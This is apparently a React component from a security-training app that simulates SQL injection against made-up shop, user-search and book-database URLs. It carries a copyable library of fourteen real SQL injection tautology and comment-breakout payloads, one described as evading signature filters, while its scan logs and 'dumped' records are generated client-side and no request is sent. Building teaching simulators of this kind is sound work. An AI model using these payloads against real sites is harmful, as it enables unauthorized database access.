import React, { useState, useEffect, useRef } from 'react';
import { Link } from 'react-router-dom';
import { ArrowLeft, Globe, Terminal, Play, RotateCcw, ShieldAlert, Server, Wifi, Cpu, CheckCircle2, XCircle, Code, Database, Search, Filter, Copy, Check } from 'lucide-react';
import { saveTestLog } from '../utils/logger';

export default function RemoteClassicInjection() {
  const [targetUrl, setTargetUrl] = useState('shop-classic.com/products?category=1');
  const [payload, setPayload] = useState("1' OR '1'='1");
  const [simulating, setSimulating] = useState(false);
  const [currentStep, setCurrentStep] = useState(0);
  const [consoleLogs, setConsoleLogs] = useState([]);
  const [simResult, setSimResult] = useState(null); // 'success' | 'failed' | null
  const [exposedData, setExposedData] = useState([]);
  const logsEndRef = useRef(null);

  // Payload Explorer / Launcher States
  const [activeCatalogTab, setActiveCatalogTab] = useState('payloads'); // 'payloads' | 'presets'
  const [payloadSearchTerm, setPayloadSearchTerm] = useState('');
  const [activeCategoryFilter, setActiveCategoryFilter] = useState('all');
  const [flashPayload, setFlashPayload] = useState(false);
  const [copiedPayload, setCopiedPayload] = useState(null);

  const presets = [
    { name: "Legacy E-Commerce Shop", url: "shop-classic.com/products?category=1", payload: "1' OR '1'='1", desc: "Tautology category injection" },
    { name: "Customer Search Node", url: "users-search.corp.net/find?id=10", payload: "10' OR 1=1 --", desc: "Integer close comment bypass" },
    { name: "Public Book Database", url: "books-query.org/details?code=B2", payload: "B2' OR 'x'='x", desc: "String match always-true condition" }
  ];

  const libraryPayloads = [
    { code: "1' OR '1'='1", label: "Standard Breakout", desc: "Escapes single quote and inserts a always-true string evaluation.", cat: "standard" },
    { code: "1' OR '1'='1' -- ", label: "Standard Breakout + double-dash", desc: "String breakout followed by double-dash comment to ignore remaining server logic.", cat: "comment" },
    { code: "1' OR '1'='1' #", label: "MySQL Comment Breakout", desc: "String breakout followed by hash comment. Common in MySQL environments.", cat: "comment" },
    { code: "1' OR 1=1 -- ", label: "Integer Tautology + double-dash", desc: "Integer comparison tautology (faster database processing) with double-dash comment.", cat: "standard" },
    { code: "1' OR 1=1 #", label: "MySQL Integer Tautology", desc: "Integer comparison tautology with hash comment targeting MySQL syntax.", cat: "comment" },
    { code: "1\" OR \"1\"=\"1", label: "Double-Quote Tautology", desc: "Double-quote based tautology comparison. Successful if server uses double quotes internally.", cat: "quotes" },
    { code: "\"1' OR '1'='1", label: "Double/Single Quote Breakout", desc: "Breakout variant starting with double quote and closing with single quote syntax.", cat: "quotes" },
    { code: "\"1' OR 1=1 -- ", label: "Variant Breakout + double-dash", desc: "Variant breakout with single quote integer tautology and comment sequence.", cat: "quotes" },
    { code: "'' OR \"1\"=\"1\"", label: "Double-Quote Empty", desc: "Empty string followed by double-quote based tautology comparison.", cat: "quotes" },
    { code: "'' OR 1=1 -- '", label: "Balanced Breakout", desc: "Balanced breakout matching trailing single quote to maintain query syntax.", cat: "bypass" },
    { code: "1 OR 1=1 -- ", label: "Unquoted Numeric Breakout", desc: "Unquoted numeric parameter breakout. Targets integer fields.", cat: "standard" },
    { code: "1' OR 2=2 -- ", label: "Signature Bypass Tautology", desc: "Slightly modified tautology comparison to bypass basic signature detectors looking for '1=1'.", cat: "bypass" },
    { code: "anything' OR '1'='1", label: "Arbitrary Prefix Breakout", desc: "String breakout starting with arbitrary characters, ensuring the OR clause executes.", cat: "standard" },
    { code: "1' OR '1'='1' AND '1'='1", label: "Chained Logic Predicate", desc: "Chained logical expressions testing operator precedence rules in SQL logic.", cat: "bypass" }
  ];

  const handlePresetSelect = (preset) => {
    if (simulating) return;
    setTargetUrl(preset.url);
    setPayload(preset.payload);
    setSimResult(null);
    setExposedData([]);
    setCurrentStep(0);
    setConsoleLogs([]);
  };

  const handleInjectPayload = (pCode) => {
    if (simulating) return;
    setPayload(pCode);
    setFlashPayload(true);
    setTimeout(() => setFlashPayload(false), 850);

    // Dynamically match and adapt a realistic target URL!
    if (pCode.includes('"')) {
      // Matches Book Database setup
      setTargetUrl("books-query.org/details?code=B2");
    } else if (!pCode.includes("'") || pCode.startsWith("10") || pCode.includes("1=1")) {
      // Matches Customer Search Node numeric setup
      setTargetUrl("users-search.corp.net/find?id=10");
    } else {
      // Matches Legacy E-Commerce Shop category setup
      setTargetUrl("shop-classic.com/products?category=1");
    }

    setSimResult(null);
    setExposedData([]);
    setCurrentStep(0);
    setConsoleLogs([]);
  };

  const handleCopyPayload = (pCode) => {
    navigator.clipboard.writeText(pCode);
    setCopiedPayload(pCode);
    setTimeout(() => setCopiedPayload(null), 2000);
  };


  useEffect(() => {
    if (consoleLogs.length === 0) return;
    if (logsEndRef.current) {
      logsEndRef.current.scrollIntoView({ behavior: 'smooth' });
    }
  }, [consoleLogs]);

  const addLog = (text, type = 'info', delay = 0) => {
    return new Promise((resolve) => {
      setTimeout(() => {
        setConsoleLogs((prev) => [...prev, { text, type, timestamp: new Date().toLocaleTimeString() }]);
        resolve();
      }, delay);
    });
  };

  const handleSimulate = async () => {
    if (simulating) return;
    if (!targetUrl) {
      alert("Please enter a target URL!");
      return;
    }
    if (!payload) {
      alert("Please enter a SQL injection payload!");
      return;
    }

    setSimulating(true);
    setSimResult(null);
    setExposedData([]);
    setCurrentStep(1);
    setConsoleLogs([]);

    // Step 1: DNS
    await addLog(`[SYSTEM] Starting remote classic injection scan against: ${targetUrl}`, 'system', 0);
    await addLog(`[DNS] Resolving hostname "${targetUrl.split('/')[0]}"...`, 'info', 500);
    const hostIp = `172.217.${Math.floor(Math.random() * 254) + 1}.${Math.floor(Math.random() * 254) + 1}`;
    await addLog(`[DNS] Resolved hostname to server IP: ${hostIp}`, 'success', 600);
    
    // Step 2: TCP Handshake
    setCurrentStep(2);
    await addLog(`[CONNECT] Initializing SSL handshake with ${hostIp}:443...`, 'info', 600);
    await addLog(`[CONNECT] Connection successfully bound. Port 443 listening.`, 'success', 400);

    // Step 3: Probe URL Parameter
    setCurrentStep(3);
    const queryString = targetUrl.includes('?') ? targetUrl.split('?')[1] : 'id=1';
    const param = queryString.split('=')[0];
    await addLog(`[PROBE] Interrogating target query parameter: "${param}"`, 'info', 700);
    await addLog(`[PROBE] Active parameters: ${queryString}`, 'info', 400);

    // Step 4: Inject Payload
    setCurrentStep(4);
    await addLog(`[PAYLOAD] Preparing classic SQL injection tautology string...`, 'info', 500);
    const fullInjectedUrl = `${targetUrl.split('?')[0]}?${param}=${encodeURIComponent(payload)}`;
    await addLog(`[HTTP] Dispatched GET request: GET https://${fullInjectedUrl} HTTP/1.1`, 'warning', 600);

    // Step 5: Verify Response
    setCurrentStep(5);
    await addLog(`[HTTP] Reading response packet bytes from remote socket...`, 'info', 600);

    const isSuccess = payload.includes("'") && (
      payload.toLowerCase().includes("or '1'='1") ||
      payload.toLowerCase().includes("or 1=1") ||
      payload.toLowerCase().includes("or 'x'='x")
    );

    if (isSuccess) {
      await addLog(`[HTTP] Status 200 OK returned in 310ms.`, 'success', 700);
      await addLog(`[RESPONSE] Response body length: 142.3 kB (Significantly larger than default 2.4 kB).`, 'warning', 400);
      await addLog(`[ANALYSIS] HTML template rendering list grid layout containing multiple un-indexed items...`, 'info', 400);
      await addLog(`[RESULT] SUCCESS! Classic SQL Tautology succeeded. SQL parser query evaluated to ALWAYS TRUE, dumping all records in database.`, 'success', 500);
      
      setExposedData([
        { id: 1, name: "Premium Laptop A1", price: "$1,299.00", stock: 14, sku: "SKU-LAP-90" },
        { id: 2, name: "Noise-Cancelling Headphones", price: "$299.00", stock: 45, sku: "SKU-HDP-04" },
        { id: 3, name: "Wireless Mechanical Keyboard", price: "$149.00", stock: 22, sku: "SKU-KBD-88" },
        { id: 4, name: "4K IPS Design Monitor", price: "$499.00", stock: 8, sku: "SKU-MON-4K" },
        { id: 5, name: "Cybersecurity Pro Shield V2", price: "$89.00", stock: 99, sku: "SKU-SHD-02" },
        { id: 6, name: "Administrator Dev-Kit Router", price: "$0.00 (EXPOSED)", stock: 1, sku: "SKU-ADMIN-KEY" }
      ]);
      setSimResult('success');
      saveTestLog('Classic SQLi', payload, 'EXPLOITED', `SELECT * FROM products WHERE category = '${payload}'`);
    } else {
      await addLog(`[HTTP] Status 200 OK returned in 120ms.`, 'success', 700);
      await addLog(`[RESPONSE] Response body length: 2.1 kB (Standard single record template).`, 'info', 400);
      await addLog(`[ANALYSIS] Only one record returned. Injection evaluated to false or query syntax failed.`, 'info', 400);
      await addLog(`[RESULT] EXPLOIT FAILED. Database query executed safely.`, 'danger', 500);
      setSimResult('failed');
      saveTestLog('Classic SQLi', payload, 'BLOCKED', `SELECT * FROM products WHERE category = '${payload}'`);
    }

    setSimulating(false);
  };

  const handleClear = () => {
    if (simulating) return;
    setTargetUrl('shop-classic.com/products?category=1');
    setPayload("1' OR '1'='1");
    setConsoleLogs([]);
    setExposedData([]);
    setSimResult(null);
    setCurrentStep(0);
  };

  return (
    <div className="space-y-8 select-none w-full">
      {/* Back Link */}
      <Link to="/attacks" className="inline-flex items-center gap-2 text-xs font-mono text-cyber-dim hover:text-cyber-blue transition-colors">
        <ArrowLeft className="w-3.5 h-3.5" />
        back to attacks dashboard
      </Link>

      {/* Header Info */}
      <div className="flex flex-col gap-2 border-b border-cyber-border/40 pb-6 w-full">
        <h1 className="text-3xl font-extrabold text-cyber-title tracking-wide uppercase">
          Remote Classic SQL <span className="text-cyber-blue">Injection Environment</span>
        </h1>
        <p className="text-cyber-text text-sm text-justify w-full leading-relaxed font-medium">
          Simulate classic SQL Tautology injection against remote HTTP parameters. Supply your target link, set dynamic payloads, and observe the server-side response behavior and data leakages.
        </p>
      </div>


      {/* Target Settings Card */}
      <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 relative overflow-hidden space-y-5 shadow-lg w-full">
        <span className="absolute top-0 left-0 right-0 h-[2px] bg-cyber-blue" />
        <h3 className="font-sans font-bold text-base text-cyber-title tracking-widest uppercase flex items-center gap-2">
          <Server className="w-4 h-4 text-cyber-blue" />
          Target Settings
        </h3>

        <div className="space-y-4 font-mono text-xs">
          {/* Target URL */}
          <div className="space-y-1.5">
            <label className="block text-[11px] font-bold text-cyber-blue uppercase tracking-wider">
              Target Parameter URL
            </label>
            <div className="relative">
              <Globe className="absolute left-3.5 top-1/2 -translate-y-1/2 w-4 h-4 text-cyber-dim/60" />
              <input
                type="text"
                value={targetUrl}
                onChange={(e) => setTargetUrl(e.target.value)}
                disabled={simulating}
                placeholder="shop-classic.com/products?category=1"
                className="w-full bg-cyber-input border border-cyber-border rounded-lg pl-10 pr-4 py-2.5 text-cyber-text placeholder-cyber-dim/40 focus:outline-none focus:border-cyber-blue focus:ring-1 focus:ring-cyber-blue/20 transition-all font-bold tracking-wide"
              />
            </div>
          </div>

          {/* SQL Payload */}
          <div className="space-y-1.5">
            <div className="flex justify-between items-center">
              <label className="block text-[11px] font-bold text-cyber-blue uppercase tracking-wider">
                SQL Injection Payload
              </label>
            </div>

            <div className="relative">
              <Code className="absolute left-3.5 top-1/2 -translate-y-1/2 w-4 h-4 text-cyber-dim/60" />
              <input
                type="text"
                value={payload}
                onChange={(e) => setPayload(e.target.value)}
                disabled={simulating}
                placeholder="1' OR '1'='1"
                className={`w-full bg-cyber-input border rounded-lg pl-10 pr-4 py-2.5 text-cyber-text placeholder-cyber-dim/40 focus:outline-none transition-all text-cyber-red font-bold font-mono tracking-wider ${
                  flashPayload
                    ? 'animate-cyber-glow border-cyber-blue ring-2 ring-cyber-blue/30 shadow-[0_0_15px_rgba(26,106,255,0.4)]'
                    : 'border-cyber-border focus:border-cyber-blue focus:ring-1 focus:ring-cyber-blue/20'
                }`}
              />
            </div>
          </div>
        </div>

        {/* Execute & Reset Controls */}
        <div className="flex gap-3 pt-2">
          <button
            onClick={handleSimulate}
            disabled={simulating}
            className={`flex-1 flex items-center justify-center gap-2 bg-cyber-blue hover:bg-cyber-blue-light text-white py-3 rounded-lg text-xs font-bold uppercase tracking-wider transition-all cursor-pointer shadow-[0_0_15px_var(--accent-glow)] ${
              simulating ? 'opacity-50 cursor-not-allowed' : ''
            }`}
          >
            <Play className={`w-3.5 h-3.5 ${simulating ? 'animate-spin' : ''}`} />
            {simulating ? "Scanning..." : "Execute Injection"}
          </button>
          <button
            onClick={handleClear}
            disabled={simulating}
            className={`p-3 bg-transparent hover:bg-cyber-border/30 border border-cyber-border text-cyber-dim hover:text-cyber-text rounded-lg transition-all cursor-pointer ${
              simulating ? 'opacity-50 cursor-not-allowed' : ''
            }`}
            title="Reset Forms"
          >
            <RotateCcw className="w-4 h-4" />
          </button>
        </div>
      </div>

      {/* Exploit Payloads Catalog */}
      <div className="bg-cyber-card border border-cyber-border rounded-xl p-6 relative overflow-hidden space-y-5 w-full shadow-xl">
        <span className="absolute top-0 left-0 right-0 h-[2px] bg-cyber-blue" />
        
        <div className="flex flex-col md:flex-row justify-between items-start md:items-center gap-4 border-b border-cyber-border/40 pb-4">
          <h3 className="font-sans font-bold text-xs text-cyber-blue uppercase tracking-widest flex items-center gap-2">
            <Terminal className="w-3.5 h-3.5" />
            Exploits Library ({libraryPayloads.length} variants)
          </h3>
        </div>

        <div className="space-y-4">
          {/* Filter Bar */}
          <div className="flex flex-col md:flex-row gap-3">
            {/* Search Bar */}
            <div className="relative flex-1">
              <Search className="absolute left-3 top-1/2 -translate-y-1/2 w-3.5 h-3.5 text-cyber-dim/60" />
              <input
                type="text"
                placeholder="Filter 14 payloads by code, keyword, description..."
                value={payloadSearchTerm}
                onChange={(e) => setPayloadSearchTerm(e.target.value)}
                className="w-full bg-cyber-input border border-cyber-border rounded-lg pl-9 pr-4 py-2 text-xs text-cyber-text placeholder-cyber-dim/40 focus:outline-none focus:border-cyber-blue focus:ring-1 focus:ring-cyber-blue/20 transition-all font-mono font-bold"
              />
            </div>
            
            {/* Category Filter Pills */}
            <div className="flex flex-wrap gap-1.5 shrink-0 items-center">
              <span className="text-[9px] font-mono text-cyber-dim uppercase tracking-wider flex items-center gap-1 mr-1">
                <Filter className="w-3 h-3 text-cyber-blue" /> Filter:
              </span>
              {[
                { id: 'all', label: 'ALL' },
                { id: 'standard', label: 'STANDARD' },
                { id: 'comment', label: 'COMMENTS' },
                { id: 'quotes', label: 'QUOTES' },
                { id: 'bypass', label: 'BYPASSES' }
              ].map((catItem) => (
                <button
                  key={catItem.id}
                  onClick={() => setActiveCategoryFilter(catItem.id)}
                  className={`px-2 py-1 rounded text-[9px] font-bold uppercase transition-all cursor-pointer ${
                    activeCategoryFilter === catItem.id
                      ? 'bg-cyber-blue text-white border border-cyber-blue'
                      : 'bg-cyber-black/50 text-cyber-dim hover:text-cyber-text border border-cyber-border hover:border-cyber-blue/30'
                  }`}
                >
                  {catItem.label}
                </button>
              ))}
            </div>
          </div>

          {/* Payloads Grid */}
          <div className="grid grid-cols-1 md:grid-cols-2 gap-4 max-h-[360px] overflow-y-auto pr-1.5 custom-scrollbar font-mono">
            {(() => {
              const filtered = libraryPayloads.filter((p) => {
                const matchesSearch =
                  p.code.toLowerCase().includes(payloadSearchTerm.toLowerCase()) ||
                  p.label.toLowerCase().includes(payloadSearchTerm.toLowerCase()) ||
                  p.desc.toLowerCase().includes(payloadSearchTerm.toLowerCase());
                
                const matchesCategory =
                  activeCategoryFilter === 'all' || p.cat === activeCategoryFilter;
                
                return matchesSearch && matchesCategory;
              });

              if (filtered.length === 0) {
                return (
                  <div className="col-span-2 py-8 text-center text-cyber-dim text-xs select-none">
                    No matching classic SQLi payloads found. Try adjusting filters or search string.
                  </div>
                );
              }

              return filtered.map((p, idx) => (
                <div
                  key={idx}
                  className="bg-cyber-black/40 border border-cyber-border rounded-lg p-3.5 space-y-2.5 flex flex-col justify-between hover:border-cyber-blue/40 hover:shadow-[0_4px_12px_var(--accent-glow)] transition-all group"
                >
                  {/* Header: Label & Category Badge */}
                  <div className="flex justify-between items-start gap-2">
                    <span className="text-[11px] font-bold text-cyber-title truncate group-hover:text-cyber-blue transition-colors">
                      {p.label}
                    </span>
                    <span className={`text-[8px] font-bold uppercase px-1.5 py-0.2 rounded border shrink-0 font-mono tracking-wider ${
                      p.cat === 'comment' ? 'bg-[#ffbd2e]/10 border-[#ffbd2e]/30 text-[#ffbd2e]' :
                      p.cat === 'quotes' ? 'bg-cyber-blue/10 border-cyber-blue/30 text-cyber-blue-light' :
                      p.cat === 'bypass' ? 'bg-[#ff3a3a]/10 border-[#ff3a3a]/30 text-[#ff3a3a]' :
                      'bg-cyber-green/10 border-cyber-green/30 text-cyber-green'
                    }`}>
                      {p.cat}
                    </span>
                  </div>

                  {/* Code Container */}
                  <div className="relative overflow-hidden bg-cyber-input border border-cyber-border/80 rounded-md py-1.5 pl-3 pr-16 flex items-center select-all group-hover:border-cyber-blue/20 transition-all">
                    <code className="text-cyber-red font-bold text-[10px] truncate select-all">{p.code}</code>
                    
                    {/* Hover action bar */}
                    <div className="absolute right-1.5 top-1/2 -translate-y-1/2 flex items-center gap-1">
                      {/* Copy Button */}
                      <button
                        onClick={() => handleCopyPayload(p.code)}
                        className="p-1 rounded hover:bg-cyber-border hover:text-cyber-blue text-cyber-dim transition-all cursor-pointer"
                        title="Copy Code"
                      >
                        {copiedPayload === p.code ? (
                          <Check className="w-3 h-3 text-cyber-green" />
                        ) : (
                          <Copy className="w-3 h-3" />
                        )}
                      </button>
                      {/* Direct Inject Button */}
                      <button
                        onClick={() => handleInjectPayload(p.code)}
                        disabled={simulating}
                        className="px-1.5 py-0.5 rounded bg-cyber-blue/10 hover:bg-cyber-blue hover:text-white border border-cyber-blue/30 hover:border-cyber-blue text-cyber-blue-light text-[9px] font-bold uppercase transition-all cursor-pointer shrink-0 disabled:opacity-40 disabled:cursor-not-allowed"
                        title="Inject into target payload parameter"
                      >
                        Inject
                      </button>
                    </div>
                  </div>

                  {/* Short Description */}
                  <p className="text-[10px] text-cyber-dim font-sans leading-normal line-clamp-2">
                    {p.desc}
                  </p>
                </div>
              ));
            })()}
          </div>
        </div>
      </div>


      {/* Exploit Status & Console Monitor at Bottom */}
      <div className="w-full space-y-6 pt-4 flex flex-col items-center">
        {/* Simulation Progress Timeline */}
        <div className="bg-cyber-card border border-cyber-border rounded-xl p-5 font-mono text-xs space-y-4 shadow-lg w-full">
          <div className="flex items-center justify-between">
            <span className="text-[10px] font-bold text-cyber-blue tracking-wider uppercase flex items-center gap-1.5">
              <Cpu className="w-3.5 h-3.5 text-cyber-blue" />
              status
            </span>
            <span className="text-[10px] text-cyber-dim font-bold">
              {currentStep === 0 ? "STANDBY" : `STAGE ${currentStep} / 5`}
            </span>
          </div>

          {/* Micro Progress Bar */}
          <div className="w-full bg-cyber-black h-1.5 rounded-full overflow-hidden border border-cyber-border">
            <div 
              className="bg-cyber-blue h-full transition-all duration-500 shadow-[0_0_8px_var(--accent-glow)]"
              style={{ width: `${(currentStep / 5) * 100}%` }}
            />
          </div>

          {/* Stages Icons Grid */}
          <div className="grid grid-cols-5 gap-2 text-center text-[9px] font-bold tracking-wider text-cyber-dim">
            <div className={currentStep >= 1 ? "text-cyber-blue" : ""}>1. DNS</div>
            <div className={currentStep >= 2 ? "text-cyber-blue" : ""}>2. TCP</div>
            <div className={currentStep >= 3 ? "text-cyber-blue" : ""}>3. PARAMS</div>
            <div className={currentStep >= 4 ? "text-cyber-blue" : ""}>4. INJECT</div>
            <div className={currentStep >= 5 ? "text-cyber-blue" : ""}>5. VERIFY</div>
          </div>
        </div>

        {/* Console Monitor Panel */}
        <div className="bg-cyber-pre border border-cyber-border rounded-xl w-full flex flex-col overflow-hidden min-h-[350px] shadow-2xl relative">
          {/* Header bar */}
          <div className="bg-cyber-card border-b border-cyber-border/70 px-4 py-3 flex items-center justify-between shrink-0">
            <div className="flex items-center gap-2">
              <span className="text-[10px] font-mono font-bold text-cyber-dim tracking-wider uppercase flex items-center gap-1.5">
                <Terminal className="w-3.5 h-3.5" />
                Terminal
              </span>
            </div>
          </div>

          {/* Terminal Body */}
          <div className="flex-1 p-4 overflow-y-auto font-mono text-[11px] leading-relaxed space-y-2 max-h-[340px] custom-scrollbar">
            {consoleLogs.length === 0 ? (
              <div className="text-cyber-dim/40 h-full flex flex-col items-center justify-center text-center p-8 select-none">
                <Terminal className="w-10 h-10 mb-2 opacity-20" />
                <span>Scanner Console Awaiting Payload.</span>
                <span className="text-[10px] block mt-1">Select Vulnerable Catalog Preset or type custom payload and execute scan sequence.</span>
              </div>
            ) : (
              consoleLogs.map((log, index) => {
                let colorClass = "text-cyber-text";
                if (log.type === 'system') colorClass = "text-cyber-blue font-bold";
                if (log.type === 'success') colorClass = "text-cyber-green font-bold";
                if (log.type === 'warning') colorClass = "text-[#ffbd2e] font-bold";
                if (log.type === 'danger') colorClass = "text-[#ff3a3a] font-bold";
                
                return (
                  <div key={index} className={`flex items-start gap-2 ${colorClass}`}>
                    <span className="text-cyber-dim/50 shrink-0 font-normal">[{log.timestamp}]</span>
                    <span className="whitespace-pre-wrap select-text">{log.text}</span>
                  </div>
                );
              })
            )}
            <div ref={logsEndRef} />
          </div>

          {/* Exposed Data Grid / Visual results */}
          {simResult === 'success' && exposedData.length > 0 && (
            <div className="border-t border-cyber-border/70 p-4 bg-cyber-card/95 backdrop-blur-sm shrink-0 animate-fade-in space-y-3 max-h-[220px] overflow-y-auto">
              <div className="flex items-center justify-between">
                <span className="text-[10px] font-mono font-bold text-cyber-green uppercase tracking-wider flex items-center gap-1.5">
                  <Database className="w-3.5 h-3.5 text-cyber-green animate-pulse" />
                  Exposed Table Output Buffer (Tautology Leak)
                </span>
                <span className="text-[9px] text-[#ff3a3a] border border-[#ff3a3a]/40 bg-[#ff3a3a]/10 px-2 py-0.5 rounded font-bold uppercase tracking-wider">
                  CRITICAL DUMP
                </span>
              </div>

              <div className="overflow-x-auto">
                <table className="w-full border-collapse text-left text-[10px] font-mono">
                  <thead>
                    <tr className="border-b border-cyber-border text-cyber-dim">
                      <th className="pb-1 font-bold pl-2">ID</th>
                      <th className="pb-1 font-bold">Product Item</th>
                      <th className="pb-1 font-bold">Catalog Price</th>
                      <th className="pb-1 font-bold">Stock</th>
                      <th className="pb-1 font-bold pr-2">Internal SKU</th>
                    </tr>
                  </thead>
                  <tbody>
                    {exposedData.map((row, idx) => (
                      <tr key={idx} className="border-b border-cyber-border/20 hover:bg-cyber-blue/[0.04] transition-colors text-cyber-text">
                        <td className="py-1.5 pl-2">{row.id}</td>
                        <td className="py-1.5 text-cyber-title font-semibold">{row.name}</td>
                        <td className="py-1.5 text-cyber-blue-light">{row.price}</td>
                        <td className="py-1.5 text-cyber-green">{row.stock}</td>
                        <td className="py-1.5 text-cyber-dim select-all">{row.sku}</td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            </div>
          )}
    </div>
    </div>

      {/* Educational Caution Alert */}
      <div className="bg-cyber-blue/5 border border-cyber-blue/30 rounded-xl p-4 text-xs font-mono leading-relaxed text-cyber-blue-light flex gap-3 items-start w-full">
        <ShieldAlert className="w-5 h-5 shrink-0 text-cyber-blue animate-pulse" />
        <div>
          <span className="font-bold text-cyber-title uppercase block mb-1">🛡 EDUCATIONAL SIMULATOR MODE</span>
          To comply with cyber safety frameworks and protect real-world systems, this module operates in a simulated laboratory. ⚙️
          No actual network requests are dispatched to remote servers; instead, the connection pipe, DNS lookups, TCP handshakes, 
          and exploit sequences are simulated in real-time in client memory for training purposes.
        </div>
      </div>
    </div>
  );
}
